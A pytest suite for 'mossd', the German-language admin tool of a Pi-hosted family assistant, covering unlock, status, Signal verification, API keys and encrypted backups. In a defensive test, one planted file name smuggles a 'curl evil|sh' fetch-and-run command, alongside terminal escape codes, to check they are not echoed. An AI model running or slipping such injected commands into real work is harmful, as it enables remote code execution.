"""Every command of `mossd`, in a folder and with stand-ins for the system and for the Signal bridge (`pi_world`).
moss itself, `gpg` and the shell are real. No secret may show up in a call or in what is printed."""

import contextlib
import json
import os
import re
import shutil
import socket
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
from pathlib import Path

import pytest
from pi_bridge import GOOD_KEY
from pi_terminal import KEY, PASTES, paste
from pi_world import DAMAGED, PI, ROOT, UNCHECKED, Pi
from signal_world import JONAS, MIKA, OWN, Bridge, text

from moss import access, protocol_file, store
from moss.__main__ import SEEN

ACCOUNT = OWN.replace("-", "")
DIGITS = "12345 67890 " * 6
GPG = shutil.which("gpg")


@pytest.fixture
def pi(tmp_path):
    pi = Pi(tmp_path)
    pi.set_up_done()
    return pi


def good(done):
    assert done.returncode == 0, done.stdout + done.stderr
    return done.stdout


def bridge_folder(pi, **files):
    folder = pi.data / "bruecke/signal-cli"
    folder.mkdir(exist_ok=True)
    for name, content in files.items():
        (folder / name.replace("_", ".")).write_text(content)
    return folder


# ---- open, start, stop


def test_the_right_password_opens_and_starts(pi):
    (pi.folder / "mounted").rename(pi.folder / "was-mounted")
    pi.image.write_text("luks laterne-7\nfile system")
    assert "moss startet" in good(pi.run("unlock", typed="laterne-7\n"))
    assert ["-o", "nodev,nosuid", f"{pi.folder}/dev/moss", str(pi.data)] in pi.calls("mount")
    assert ["start", "--no-block", "moss.target"] in pi.calls("systemctl")
    assert "laterne" not in (pi.folder / "calls.jsonl").read_text()


def test_a_wrong_password_is_one_sentence_and_starts_nothing(pi):
    (pi.folder / "mounted").rename(pi.folder / "was-mounted")
    pi.image.write_text("luks laterne-7\nfile system")
    done = pi.run("unlock", typed="falsch\n")
    assert done.returncode == 1
    assert done.stderr == "Das Passwort stimmt nicht. Nichts wurde gestartet.\n"
    assert not pi.calls("mount")
    assert not [call for call in pi.calls("systemctl") if call[0] == "start"]


def shut_with(pi, status):
    """The area is shut, and the check of its file system ends like this."""
    (pi.folder / "mounted").rename(pi.folder / "was-mounted")
    pi.image.write_text("luks laterne-7\nfile system")
    (pi.folder / "fsck").write_text(str(status))


@pytest.mark.parametrize("status", [0, 1])
def test_the_file_system_is_checked_before_it_is_mounted(pi, status):
    shut_with(pi, status)
    assert "moss startet" in good(pi.run("unlock", typed="laterne-7\n"))
    lines = map(json.loads, (pi.folder / "calls.jsonl").read_text().splitlines())
    [check, mount] = [call for call in lines if call[0] in ("fsck.ext4", "mount")]
    assert check == ["fsck.ext4", "-f", "-p", f"{pi.folder}/dev/moss"]  # `-p` never does what needs a question
    assert mount[0] == "mount"


@pytest.mark.parametrize(
    "status",
    [2, 4, 8],
)
def test_an_area_that_is_damaged_or_cannot_be_checked_stays_shut(pi, status):
    shut_with(pi, status)
    for _ in range(2):  # it asks for the password again: nothing of the first try is left open
        done = pi.run("unlock", typed="laterne-7\n")
        assert (done.returncode, done.stderr) == (1, (DAMAGED if 4 <= status <= 7 else UNCHECKED).format(status))
        assert done.stdout == "Ich sehe den Datenbereich durch. Das kann eine Minute dauern.\n"
        assert not (pi.folder / "dev/moss").exists()
    assert not pi.calls("mount")
    assert not [call for call in pi.calls("systemctl") if call[0] == "start"]
    assert len(pi.calls("fsck.ext4")) == 2
    assert "\n## The data area stays shut\n" in (ROOT / "docs/pi.md").read_text(encoding="utf-8")
    logged = (pi.folder / "logged").read_text()
    assert logged == f"-t moss-fsck\nmoss: UNEXPECTED INCONSISTENCY\nCode {status}\n"


@pytest.mark.parametrize(
    "found",
    [
        True,
    ],
)
def test_files_that_lost_their_name_are_told(pi, found):
    shut_with(pi, 1)
    (pi.data / "lost+found").mkdir()
    if found:
        (pi.data / "lost+found/#12").touch()
    assert ("Dateien ohne Namen gefunden (lost+found)" in good(pi.run("unlock", typed="laterne-7\n"))) == found


def commands():
    """What `mossd` knows: the labels of its last `case`, and the files beside it."""
    script = (PI / "mossd").read_text(encoding="utf-8")
    cases = script.split("case $befehl in # each one is a function with this name\n")[1].split("*) # or a file")[0]
    labels = [arm.split(")")[0].split("|") for arm in cases.split(";;")]
    files = [path.stem.replace("-", " ", 1) for path in (PI / "commands").glob("*.sh")]
    return {name.strip(' "\\\n') for one in labels for name in one} - {""} | set(files)


NEEDS_NO_AREA = {"unlock", "stop", "status", "setup", "set backup-key", "set fetch-key"}


def test_every_command_is_in_the_help_and_runs_only_with_the_area_open(pi):
    text = good(pi.run())
    names = re.findall(r"^  ([a-z]+(?: [a-z][a-z-]*)?)", text, re.MULTILINE)
    assert sorted(names) == sorted(commands())
    assert pi.run("set-fetch-key").stderr == pi.run("set").stderr == text  # one way to write each of them
    (pi.folder / "mounted").rename(pi.folder / "was-mounted")
    for name in set(names) - NEEDS_NO_AREA:
        done = pi.run(*name.split(), typed="x\n" * 5)
        assert (done.returncode, "Zuerst: sudo mossd unlock" in done.stderr) == (1, True), name
    assert not pi.calls("systemd-run")
    assert not [call for call in pi.calls("systemctl") if call[0] == "start"]


def not_there(text):
    """The names in a text that do not exist: commands, services and files of `deploy`."""
    known = commands()
    said = re.findall(r"\bmossd ([a-z][a-z-]*)(?: ([a-z][a-z-]*))?", text)
    units = re.findall(r"\b(moss-[a-z]+)\.(service|timer)\b", text)
    units += [(name, "service") for name in re.findall(r"(?:systemctl [a-z]+|journalctl -u) (moss-[a-z]+)", text)]
    return [
        *(name for name in re.findall(r"\bsudo (moss[\w-]*)", text) if name != "mossd"),
        *(name for name in (" ".join(words).strip() for words in said) if not known & {name, name.split()[0]}),
        *(name for name, kind in units if not (PI / f"units/{name}.{kind}").exists()),
        *(name for name in re.findall(r"\bdeploy/[\w./-]*\w", text) if not (ROOT / name).exists()),
    ]


def test_messages_and_guides_name_nothing_that_does_not_exist():
    texts = [path for path in (ROOT / "deploy").rglob("*") if path.is_file() and "__pycache__" not in path.parts]
    texts += [ROOT / "README.md", ROOT / ".github/workflows/ci.yml", *(ROOT / "docs").glob("*.md")]
    assert {str(path): found for path in texts if (found := not_there(path.read_text(encoding="utf-8")))} == {}
    planted = "sudo moss-tool status, mossd wave, mossd add uncle, mossd set username NAME, moss-rocket.timer"
    planted += ", journalctl -u moss-lamp, deploy/pi/none.sh"
    assert not_there(planted) == ["moss-tool", "wave", "add uncle", "moss-rocket", "moss-lamp", "deploy/pi/none.sh"]


def test_stop_waits_for_the_services_too(pi):
    good(pi.run("stop"))
    [stop] = [call for call in pi.calls("systemctl") if call[1] == "moss.target"]
    assert stop == ["stop", "moss.target", "moss-*.path", "moss-*.timer", "moss-*.service"]


def test_the_overview(pi):
    (pi.data / "leben/moss").write_text("1800000000\n")
    (pi.data / "daten/moss.db.alt-20261224T000000Z").touch()
    (pi.outbox / "moss-20261223T023000Z.db.gpg").touch()
    (pi.outbox / "moss-20261224T023000Z.db.gpg").touch()
    said = good(pi.run("status"))
    assert "moss-20261224T023000Z.db.gpg, vor 0 Minuten" in said
    assert "Claude-Freigabe:  fehlt" in said
    assert "moss.db.alt-20261224T000000Z" in said
    assert re.search("letztes Zeichen:  (vor|in der Zukunft)", said)


def test_the_overview_shows_no_foreign_file(pi):
    (pi.data / "leben/moss").symlink_to(pi.folder / "secret")
    (pi.folder / "secret").write_text("1800000000")
    assert "letztes Zeichen:  noch keins" in good(pi.run("status"))


def line_of(pi, name, said=None):
    """`said`: an overview that is there already. Each one takes seconds."""
    [line] = [line for line in (said or good(pi.run("status"))).splitlines() if line.startswith(name)]
    return line


def told(pi, **units):
    (pi.folder / "units.json").write_text(json.dumps({f"moss-{name}.service": what for name, what in units.items()}))


@pytest.mark.parametrize(
    ("result", "words"),
    [
        ("exec-condition", "Thu 15:00, nichts zu tun,"),  # what systemd says after each look at a healthy bridge
        ("timeout", "Thu 15:00, FEHLER (timeout): journalctl -u moss-watch,"),
    ],
)
def test_the_overview_reads_the_watch_the_right_way_round(pi, result, words):
    told(pi, watch={"Result": result, "InactiveExitTimestamp": "Thu 15:00"})
    assert words in line_of(pi, "watch:")


def test_a_run_that_never_was_is_no_success(pi):
    assert line_of(pi, "backup:").split(None, 1)[1] == "noch nicht gelaufen, Zeitplan active"


@pytest.mark.parametrize(
    ("minutes", "is_dead"),
    [
        (19, False),
        (21, True),
    ],
)
def test_an_old_sign_of_life_is_not_calm(pi, minutes, is_dead):
    (pi.data / "leben/moss").write_text(f"{int(time.time()) - minutes * 60}\n")
    assert ("moss arbeitet NICHT" in line_of(pi, "letztes Zeichen:")) == is_dead


def test_the_overview_names_what_waits(pi):
    calm = good(pi.run("status"))
    assert "Uhr:" not in calm
    assert "Neustart:" not in calm
    (pi.folder / "no-clock").touch()
    (pi.folder / "run/reboot-required").touch()
    assert "NICHT aus dem Netz gestellt" in line_of(pi, "Uhr:")
    assert "FÄLLIG" in line_of(pi, "Neustart:")


RUNS = "moss: Der Chat über Signal läuft. Strg-C beendet ihn.\n"
PARTLY = "passt nur zum Teil zu dieser Version:"
NEW = "Eine neue entsteht am Mac: sudo mossd set claude-release FILE"


@pytest.mark.parametrize(
    ("log", "words"),
    [
        (None, "der Schlüssel fehlt"),
        (RUNS, "abgelegt, nichts beanstandet"),
        (f"{access.NO_RELEASE}\n{RUNS}", "passt nicht zu dieser Version"),
        (f"{access.NO_ASSIGNING}\n{RUNS}", f"{PARTLY} Claude ordnet keine Sätze zu. {NEW}"),
        (f"{access.NO_TALK}\n{RUNS}", f"{PARTLY} Claude führt keine Gespräche. {NEW}"),
        (
            f"{access.NO_ASSIGNING}\n{access.NO_TALK}\n{RUNS}",
            f"{PARTLY} Claude ordnet keine Sätze zu und führt keine Gespräche. {NEW}",
        ),
        (f"{access.NO_DOOR}\n{RUNS}", "Claude ist AUS"),
        (f"{RUNS}moss: claude off until restart: key\n", "Claude ist AUS"),
        ("moss: claude day ok\n", "steht nicht im Log"),  # the start is no longer in the log
    ],
    ids=["no key", "runs", "no release", "no assigning", "no talk", "neither", "no door", "off", "no start"],
)
def test_the_overview_says_when_claude_cannot_be_asked(pi, log, words):
    folder = pi.data / "chat/.config/moss"
    (folder / "claude-release.json").touch()
    told(pi, chat={"InvocationID": "0f"})
    if log is not None:
        (folder / "claude.env").touch()
        (pi.folder / "journal").write_text(log)
    assert words in line_of(pi, "Claude-Freigabe:")


def test_the_overview_says_while_the_model_has_not_seen_all_that_is_open(pi):
    (place := pi.folder / "opt/moss/modell").mkdir(parents=True)
    (place / "gemma-4-E2B-it.litertlm").touch()
    seen = SEEN.format(texts=3, seconds=5)
    for state, log, is_looking in (
        ("bereit", RUNS, True),
        ("arbeitet", RUNS, True),
        ("bereit", f"{RUNS}{seen}\n", False),
        ("bereit", "moss: claude day ok\n", False),  # the start is no longer in the log: nobody knows
        ("startet", RUNS, False),
    ):
        (pi.folder / "model").write_text(state)
        told(pi, chat={"InvocationID": "0f"}, model={"ActiveState": "active"})
        (pi.folder / "journal").write_text(log)
        line = line_of(pi, "Sprachmodell:")
        assert ("moss sieht noch durch, was offen ist" in line) is is_looking, (state, log, line)
        assert "FEHLER" not in line


def test_the_overview_names_only_what_moss_has_named(pi):
    names = (
        "moss.db.alt-20261224T000000Z ~",
        "moss.db.alt-x;curl evil|sh",
        "moss.db.alt-\x1b[2J",
        "zurueckgeholt.db.neu",
    )
    for name in (*names, "moss.db.alt-20261224T000000Z-wal", f"moss.db.vor-{'a' * 40}", "zurueckgeholt.db.part"):
        (pi.data / "daten" / name).touch()
    (pi.data / "bruecke/signal-cli-alt-20261224-120000").mkdir()
    (pi.outbox / "moss-\x1b[2JZ.db.gpg").touch()
    said = good(pi.run("status"))
    lines = [line.split(None, 3)[3] for line in said.splitlines() if line.startswith("liegt noch da:")]
    assert [line.rsplit("/", 1)[-1] for line in lines] == [
        "moss.db.alt-20261224T000000Z-wal",
        f"moss.db.vor-{'a' * 40}",
        "zurueckgeholt.db.part",
        "signal-cli-alt-20261224-120000",
        "4 mit Namen, die moss nicht vergibt. Nichts löschen, nachfragen",
    ]
    assert "\x1b" not in said
    assert "letzte Sicherung: noch keine" in said


# ---- a step stands behind the wall of its service


def test_a_step_has_name_folders_and_environment_of_its_service(pi):
    good(pi.run("add", "parent", typed=MIKA))
    [call] = pi.calls("systemd-run")
    assert any(re.fullmatch("--unit=moss-step-[0-9]+-[0-9]+", one) for one in call)
    assert "--description=mossd" in call  # else systemd writes the whole command into the log
    given = {call[at + 1] for at, one in enumerate(call) if one == "-p"}
    data = pi.data
    signal = f"signal:{data}/chat/.config/moss/signal"
    folders = {f"BindPaths={data}/{name}" for name in ("daten", "chat", "leben", signal)}
    folders.add(f"BindPaths=-{data}/modell:{data}/chat/.config/moss/modell")
    more = {f"InaccessiblePaths={pi.outbox}", "KillSignal=SIGINT", "TimeoutStopSec=9"}  # so Ctrl-C ends it at once
    assert given == {*folders, *more, f"Environment=HOME={data}/chat", "MemoryMax=512M"}


def test_every_program_of_moss_and_signal_runs_through_a_step():
    lines = (PI / "mossd").read_text(encoding="utf-8").splitlines()
    uses = [line for line in lines if re.search(r"\$(PYTHON|SIGNAL_CLI)\b", line)]
    assert len(uses) >= 5
    assert [line for line in uses if not re.search(r"\bals (\w+|\"\$dienst\") --", line)] == [
        '        "$PYTHON" -P -s -m moss.backup restore --from "$quelle" --to "$ZURUECK" || halt "Nichts zurückgeholt."'
    ]  # the end of a longer command that begins with `als`


def test_no_here_string_and_no_eval():
    """bash can put a here string into a file on the disk."""
    source = (PI / "mossd").read_text(encoding="utf-8")
    assert "<<" not in source
    assert "eval" not in source


# ---- Signal


def test_taking_over_the_account(pi):
    typed = f"{OWN}\n{' '.join([GOOD_KEY[:32], GOOD_KEY[32:]])}\n"
    done = pi.run("add", "account", typed=typed)
    assert "Das Konto ist da" in good(done)
    assert [path.name for path in (pi.data / "bruecke").iterdir()] == ["signal-cli"]
    everything = done.stdout + done.stderr + (pi.folder / "calls.jsonl").read_text()
    assert GOOD_KEY not in everything
    assert ACCOUNT not in everything
    stop, start = [
        call for call in pi.calls("systemctl") if call[0] in ("stop", "start") and "moss-step" not in call[1]
    ]
    assert (stop, start) == (["stop", "moss-bridge.service"], ["start", "--no-block", "moss-bridge.service"])
    again = pi.run("add", "account", typed=typed)
    assert again.returncode == 1
    assert "Hier liegt schon ein Konto" in again.stderr


def test_a_wrong_key_and_starting_afresh(pi):
    done = pi.run("add", "account", typed=f"{ACCOUNT}\n{'x' * 64}\n")
    assert done.returncode == 1
    assert "Ein Wert stimmt nicht, nichts ist umgezogen" in done.stderr
    assert "Beiseitegelegt" in good(pi.run("reset", "account", typed=f"ja\n{ACCOUNT}\n{GOOD_KEY}\n"))
    assert len(list((pi.data / "bruecke").glob("signal-cli-alt-*"))) == 1  # nothing is deleted


def test_swapped_values_are_not_sent(pi):
    done = pi.run("add", "account", typed=f"{GOOD_KEY}\n{ACCOUNT}\n")
    assert "Nichts wurde geschickt" in done.stderr
    assert not pi.calls("systemd-run")


def test_the_user_name(pi):
    for name in ("mo", "x" * 33, "1moss", "moss-muster", "möss", "moss.", "moss.1", "moss x", "--help", ""):
        done = pi.run("set", "username", name)
        assert (done.returncode, "Er hat 3 bis 32 Zeichen" in done.stderr) == (1, True), name
    assert not pi.calls("systemd-run")
    bridge_folder(pi)
    for name in ("moss_muster", "Mo5", "moss.27"):
        said = good(pi.run("set", "username", name))
        assert f"Your new username: {name}" in said
        assert "Die Zahl am Ende gehört dazu" in said
    steps = [call[call.index("--scrub-log") + 1 :] for call in pi.calls("systemd-run")]
    assert steps[-2:] == [["updateAccount", "--username", "moss.27"], ["updateProfile", "--given-name", "moss"]]
    calls = [call for call in pi.calls("systemctl") if call[-1] == "moss-bridge.service" and call[0] != "show"]
    assert calls[-2:] == [["stop", "moss-bridge.service"], ["start", "--no-block", "moss-bridge.service"]]
    done = pi.run("set", "username", "taken")
    assert done.returncode == 1
    assert "Der Name ist nicht gesetzt" in done.stderr
    assert "gehört dazu" not in done.stdout


def test_the_own_identifier(pi):
    lines = [json.dumps(one) for one in (text("rote laterne 7"), text("anderes", JONAS))]
    bridge_folder(pi, inbox_jsonl="\n".join(lines))
    assert (
        pi.run("find", "id").returncode == 1
    )  # no word yet, but the bridge already stands: else it would take the word
    assert ["stop", "moss-bridge.service"] in pi.calls("systemctl")
    done = pi.run("find", "id", typed="rote laterne 7\n")
    assert MIKA in good(done)
    assert JONAS not in done.stdout
    assert "laterne" not in (pi.folder / "calls.jsonl").read_text()
    assert "Niemand hat dieses Wort geschickt." in good(pi.run("find", "id", typed="blaue laterne\n"))


def test_parents(pi):
    assert "member 1" in good(pi.run("add", "parent", typed=f"{MIKA}\n"))
    assert good(pi.run("reports")) == "Nichts gemeldet.\n" and "Feedback:" not in good(pi.run("status"))
    with contextlib.closing(sqlite3.connect(pi.data / "daten/moss.db")) as conn:
        now = int(time.time())
        for text, is_health in (("zu viele Fragen", False), ("Kinderarzt fehlt", True)):
            protocol_file.add_feedback(conn, 1, now, "abc1234", text, None, confidential=is_health)
    assert "Feedback:         2 in den letzten acht Wochen, 2 neu." in good(pi.run("status"))
    said, shared = good(pi.run("reports")), good(pi.run("reports", "--share"))
    assert "Kinderarzt" in said and "Kinderarzt" not in shared and "zu viele Fragen" in shared
    assert "2 in den letzten acht Wochen, nichts neu." in good(pi.run("status"))
    assert pi.run("reports", "--shar").returncode == 1
    assert "member 2" in good(pi.run("add", "parent", typed=f"{JONAS}\n"))
    good(pi.run("move", "parent", "1", "2"))
    good(pi.run("remove", "parent", "2"))
    good(pi.run("move", "parent", "1", typed=f"{OWN}\n"))
    with sqlite3.connect(pi.data / "daten/moss.db") as conn:
        assert conn.execute("SELECT id, address, active FROM member").fetchall() == [(1, OWN, 1), (2, MIKA, 0)]
    assert MIKA not in (pi.folder / "calls.jsonl").read_text()
    assert pi.run("remove", "parent", "1; x").returncode == 1


def identities(pi):
    return json.loads((pi.data / "bruecke/signal-cli/identities.json").read_text())


def new_phone(pi):
    digits = "".join(DIGITS.split())
    known = {MIKA: ["UNTRUSTED", digits], JONAS: ["TRUSTED_UNVERIFIED", digits], OWN: ["TRUSTED_VERIFIED", digits]}
    bridge_folder(pi, identities_json=json.dumps(known))


def test_a_new_safety_number_is_accepted_after_comparing(pi):
    new_phone(pi)
    done = pi.run("verify", "parent", typed=f"ja\n\n{DIGITS}\n")
    assert "Angenommen" in good(done)
    assert [state for state, _ in identities(pi).values()] == [
        "TRUSTED_VERIFIED",
        "TRUSTED_UNVERIFIED",
        "TRUSTED_VERIFIED",
    ]
    assert OWN not in done.stdout + done.stderr  # the Account ID opens the account
    assert "12345" not in done.stdout + done.stderr  # so nobody can copy the digits from here
    assert ["start", "--no-block", "moss-bridge.service"] in pi.calls("systemctl")


def test_one_wrong_digit_accepts_nothing_and_leaves_the_bridge_off(pi):
    new_phone(pi)
    done = pi.run("verify", "parent", typed=f"ja\n\n{DIGITS.replace('7', '8', 1)}\n")
    assert done.returncode == 1
    assert "nichts angenommen" in done.stderr
    assert identities(pi)[MIKA][0] == "UNTRUSTED"
    assert not [call for call in pi.calls("systemctl") if call[0] == "start"]


def test_digits_that_are_not_60_are_asked_for_again(pi):
    new_phone(pi)
    assert "Angenommen" in good(pi.run("verify", "parent", typed=f"ja\n\n12345\n{DIGITS}\n"))


def test_no_digits_accept_nothing(pi):
    new_phone(pi)
    done = pi.run("verify", "parent", typed="ja\n\n\n")
    assert (done.returncode, done.stderr.splitlines()[-1][-31:]) == (1, "Abgebrochen. Nichts angenommen.")
    assert identities(pi)[MIKA][0] == "UNTRUSTED"
    assert not [call for call in pi.calls("systemd-run") if "trust" in call]


def test_it_says_never_to_ask_within_signal(pi):
    new_phone(pi)
    said = good(pi.run("verify", "parent", typed=f"ja\n\n{DIGITS}\n"))
    before, after = said.split("2. Der Elternteil schreibt")
    assert "NIE ÜBER SIGNAL FRAGEN" in before
    assert "das nur ihr beide wisst" in before
    assert "NIE aus einer\n   Nachricht" in after


def test_without_a_new_phone_nothing_is_accepted(pi):
    new_phone(pi)
    assert pi.run("verify", "parent", typed="nein\n").returncode == 1
    assert identities(pi)[MIKA][0] == "UNTRUSTED"
    assert not pi.calls("systemd-run")
    assert ["stop", "moss-bridge.service"] in pi.calls("systemctl")


@pytest.mark.parametrize("yes", ["jaa\nja"])
def test_a_yes_in_any_spelling_and_a_slip_is_asked_again(pi, yes):
    new_phone(pi)
    good(pi.run("verify", "parent", typed=f"{yes}\n\n{DIGITS}\n"))


def test_a_slip_does_not_turn_the_bridge_off(pi):
    new_phone(pi)
    done = pi.run("verify", "parent", typed="jq\n")
    assert done.returncode == 1
    assert "Keine Antwort" in done.stderr
    assert not [call for call in pi.calls("systemctl") if call[0] == "stop" and "moss-step" not in call[1]]


# ---- the watch over the account


@pytest.mark.parametrize(
    ("answer", "status"),
    [
        ({"result": []}, (0, 1)),
        ({"result": [{"number": None, "aci": OWN}]}, (1, 0)),
        ({"error": {"code": -1, "message": "geheim"}}, (1, 1)),
        (None, (1, 1)),
    ],
    ids=["no account", "an account", "an error", "hangs up"],
)
def test_the_watch_acts_only_on_a_bridge_without_an_account(answer, status):
    """With a socket path of its own: the one of the Pi is fixed."""

    class Asked(Bridge):
        def _listaccounts(self, params):
            return None if answer is None else self._line(**answer)

    with tempfile.TemporaryDirectory(prefix="pi-", dir="/tmp") as folder, socket.socket(socket.AF_UNIX) as listening:
        path = Path(folder) / "socket"
        listening.bind(str(path))
        path.chmod(0o600)
        listening.listen()

        def serve():
            for _ in range(2):
                Asked().serve(listening.accept()[0])

        threading.Thread(target=serve, daemon=True).start()
        assert (ask_watch(path), ask_watch(path, "mit")) == status  # `mossd monthly` asks for the opposite


def test_the_watch_does_nothing_without_a_bridge(tmp_path):
    assert ask_watch(tmp_path / "socket") == 1


def ask_watch(path, *words):
    source = (PI / "has_account.py").read_text(encoding="utf-8")
    fixed = "/var/lib/moss/chat/.config/moss/signal/socket"
    assert source.count(fixed) == 1
    env = {"PYTHONPATH": f"{ROOT}/src", "PATH": os.environ["PATH"]}
    command = [sys.executable, "-P", "-s", "-c", source.replace(fixed, str(path)), *words]
    return subprocess.run(command, env=env, check=False, timeout=20).returncode


# ---- Claude and Google


def test_the_key_for_claude(pi):
    secret = "sk-ant-kunstwort-0123456789"
    done = pi.run("set", "claude-key", typed=f"{secret}\n")
    good(done)
    file = pi.data / "chat/.config/moss/claude.env"
    assert file.read_text() == f"MOSS_CLAUDE_KEY={secret}\n"
    assert file.stat().st_mode & 0o777 == 0o600
    assert "kunstwort" not in done.stdout + done.stderr + (pi.folder / "calls.jsonl").read_text()
    assert pi.run("set", "claude-key", typed="zu kurz\n").returncode == 1
    assert secret in file.read_text()


@pytest.mark.parametrize(
    ("command", "place"),
    [
        ("claude-release", "chat/.config/moss/claude-release.json"),
        ("google-client", "kalender/.config/moss/google-client.json"),
    ],
)
def test_a_file_from_the_mac(pi, command, place):
    brought = pi.folder / "from the mac.json"
    content = '{"kunstwort": 1}' if command == "claude-release" else '{"installed": {"client_secret": "kunstwort"}}'
    brought.write_text(content)
    good(pi.run("set", command, str(brought)))
    assert (pi.data / place).read_text() == content
    assert (pi.data / place).stat().st_mode & 0o777 == 0o600
    assert "kunstwort" not in (pi.folder / "calls.jsonl").read_text()
    assert pi.run("set", command, str(pi.folder / "none")).returncode == 1
    brought.write_text('{"installed": {"client_secret": 1}}' if command == "claude-release" else "{}")
    assert pi.run("set", command, str(brought)).returncode == 1  # the file of the other command
    assert (pi.data / place).read_text() == content


def test_the_calendar(pi):
    good(pi.run("add", "parent", typed=f"{MIKA}\n"))
    assert "Noch ist kein Kalender erlaubt." in good(pi.run("calendar", "read"))
    wanted = {
        ("show",): ["--show"],
        ("login",): ["--login", "--port", "8765"],
        ("allow", "1", "both"): ["--allow", "1", "--for", "both"],
        ("allow", "1", "2"): ["--allow", "1", "--for", "2"],
        ("forget", "1"): ["--forget", "1"],
        ("login-write",): ["--login-write", "--port", "8765"],
        ("write", "1"): ["--write", "1"],
    }
    for words, options in wanted.items():
        done = pi.run("calendar", *words)  # there is no login and no network: moss itself says so
        assert done.stderr.startswith("moss-calendar: "), done.stderr
        assert pi.calls("systemd-run")[-1][-len(options) :] == options
    assert pi.run("calendar", "allow", "1", "alle").returncode == 1


def test_the_overview_says_whether_moss_can_enter_appointments(pi):
    good(pi.run("add", "parent", typed=f"{MIKA}\n"))
    assert "nicht eingerichtet" in line_of(pi, "Eintragen:")
    token = pi.data / "kalender/.config/moss/google-events-token.json"
    token.parent.mkdir(parents=True, exist_ok=True)
    token.write_text("{}")
    assert "sudo mossd calendar write N" in line_of(pi, "Eintragen:")


@contextlib.contextmanager
def entering(pi, waits):
    """moss may enter appointments into a calendar, and one waits for that."""
    good(pi.run("add", "parent", typed=f"{MIKA}\n"))
    token = pi.data / "kalender/.config/moss/google-events-token.json"
    token.parent.mkdir(parents=True, exist_ok=True)
    token.write_text("{}")
    with contextlib.closing(store.open_store(pi.data / "daten/moss.db")) as conn:
        store.allow_calendar(conn, 1, "familie-muster", None)
        store.set_target(conn, 1)
        if waits:
            store.enter_appointment(conn, 1, ("2027-02-14", None, "10:00", "Kunstwort"), 60, 1, health=True)
        yield conn


@pytest.mark.parametrize(("waits", "says"), [(False, "nichts wartet"), (True, "1 warten auf Google")])
def test_the_overview_says_how_many_appointments_wait(pi, waits, says):
    with entering(pi, waits):
        assert line_of(pi, "Eintragen:").endswith(f"  geht, {says}")


@pytest.mark.parametrize(
    ("problem", "command"), [("login", "login-write"), ("refused", "show"), ("unreadable", "read")]
)
def test_the_overview_says_what_helps_if_moss_cannot_enter_appointments(pi, problem, command):
    with entering(pi, True) as conn:
        store.set_target_problem(conn, problem)
        line = line_of(pi, "Eintragen:")
        assert "1 warten auf Google" in line and line.endswith(f"sudo mossd calendar {command}")
        assert "Kunstwort" not in line


# ---- backup


@pytest.fixture(scope="module")
def key(tmp_path_factory):
    if GPG is None:
        pytest.skip("no gpg")
    home = Path(tempfile.mkdtemp(prefix="pi-", dir="/tmp"))
    env = {"GNUPGHOME": str(home), "PATH": os.environ["PATH"]}

    def gpg(*args):
        return subprocess.run([GPG, "--batch", *args], env=env, check=True, capture_output=True, timeout=25).stdout

    gpg("--passphrase", "", "--quick-generate-key", "moss-backup", "default", "default", "never")
    public = tmp_path_factory.mktemp("key") / "public.asc"
    public.write_bytes(gpg("--armor", "--export", "moss-backup"))
    yield public, gpg("--armor", "--export-secret-keys", "moss-backup").decode()
    subprocess.run(["gpgconf", "--kill", "all"], env=env, check=False, timeout=20)
    shutil.rmtree(home)


def test_back_up_get_back_and_swap(pi, key):
    public, private = key
    good(pi.run("add", "parent", typed=f"{MIKA}\n"))
    good(pi.run("set", "backup-key", str(public)))
    assert "1 Mitglieder" in good(pi.run("backup"))
    good(pi.run("add", "parent", typed=f"{JONAS}\n"))
    done = pi.run("restore", typed=private + "\n")
    assert "1 Mitglieder" in good(done)
    assert "PRIVATE" not in (pi.folder / "calls.jsonl").read_text()
    [step] = [call for call in pi.calls("systemd-run") if "restore" in call]
    assert not [one for one in step if "RuntimeDirectory" in one]  # /run is the same for every service
    assert private.splitlines()[5] not in done.stdout + done.stderr
    [left] = [path for path in (pi.data / "daten").iterdir() if path.name not in ("moss.db", "moss.db.lock")]
    assert left.name == "zurueckgeholt.db"
    assert "Es liegt noch eine" in pi.run("restore", typed=private).stderr  # never over an old one
    assert "Getauscht" in good(pi.run("swap", typed="ja\n"))
    calls = [call for call in pi.calls("systemctl") if "moss.target" in call]
    assert [call[0] for call in calls if call[0] in ("stop", "start")] == ["stop", "start"]
    with sqlite3.connect(pi.data / "daten/moss.db") as conn:
        assert conn.execute("SELECT count(*) FROM member").fetchone() == (1,)
    assert len(list((pi.data / "daten").glob("moss.db.alt-*Z"))) == 1


def in_one_line(armored):
    return "".join(armored.split("\n"))  # what a password field makes of it


@pytest.mark.parametrize(
    "note",
    [
        lambda key: in_one_line(key) + "\n",
        in_one_line,  # and no Enter behind it
        lambda key: " ".join(key.split("\n")) + "\n",
        lambda key: key.replace("\n\n", "\nComment: Muster\n\n", 1).replace("\n", "\r\n"),
    ],
    ids=["one line", "no enter", "spaces", "with a comment"],
)
def test_a_key_that_lost_its_lines_brings_the_backup_back(pi, key, note):
    public, private = key
    good(pi.run("add", "parent", typed=f"{MIKA}\n"))
    good(pi.run("set", "backup-key", str(public)))
    good(pi.run("backup"))
    done = pi.run("restore", typed=note(private))
    assert "1 Mitglieder" in good(done)
    # a line of the private half only: the rest of it stands in the public key too
    secret = next(line[:20] for line in private.splitlines()[2:] if line[:20] not in public.read_text())
    assert secret not in done.stdout + done.stderr
    assert not [path for path in pi.folder.rglob("*") if path.is_file() and secret.encode() in path.read_bytes()]


def test_a_backup_from_the_mac_on_a_new_device(pi, key):
    public, private = key
    good(pi.run("add", "parent", typed=f"{MIKA}\n"))
    good(pi.run("set", "backup-key", str(public)))
    good(pi.run("backup"))
    [sealed] = pi.outbox.iterdir()
    brought = sealed.rename(pi.folder / sealed.name)
    (pi.data / "daten").rename(pi.folder / "old device")
    (pi.data / "daten").mkdir(mode=0o700)
    good(pi.run("restore", str(brought), typed=private + "\n"))
    assert not list((pi.folder / "run").glob("moss-restore*"))
    assert "Eingesetzt" in good(pi.run("swap"))
    with sqlite3.connect(pi.data / "daten/moss.db") as conn:
        assert conn.execute("SELECT address FROM member").fetchall() == [(MIKA,)]


def test_another_window_keeps_its_file(pi):
    others = [pi.folder / "run" / name for name in ("moss-restore", "moss-restore.1")]
    for other in others:
        other.mkdir()
    good(pi.run("status"))
    assert [other.exists() for other in others] == [True, True]


def test_what_a_broken_off_attempt_left_is_named(pi):
    (pi.outbox / "moss-20261224T023000Z.db.gpg").write_text("x")
    left = pi.data / "daten/zurueckgeholt.db.part"
    left.touch()
    done = pi.run("restore", typed="irgendwas\n")
    assert done.returncode == 1
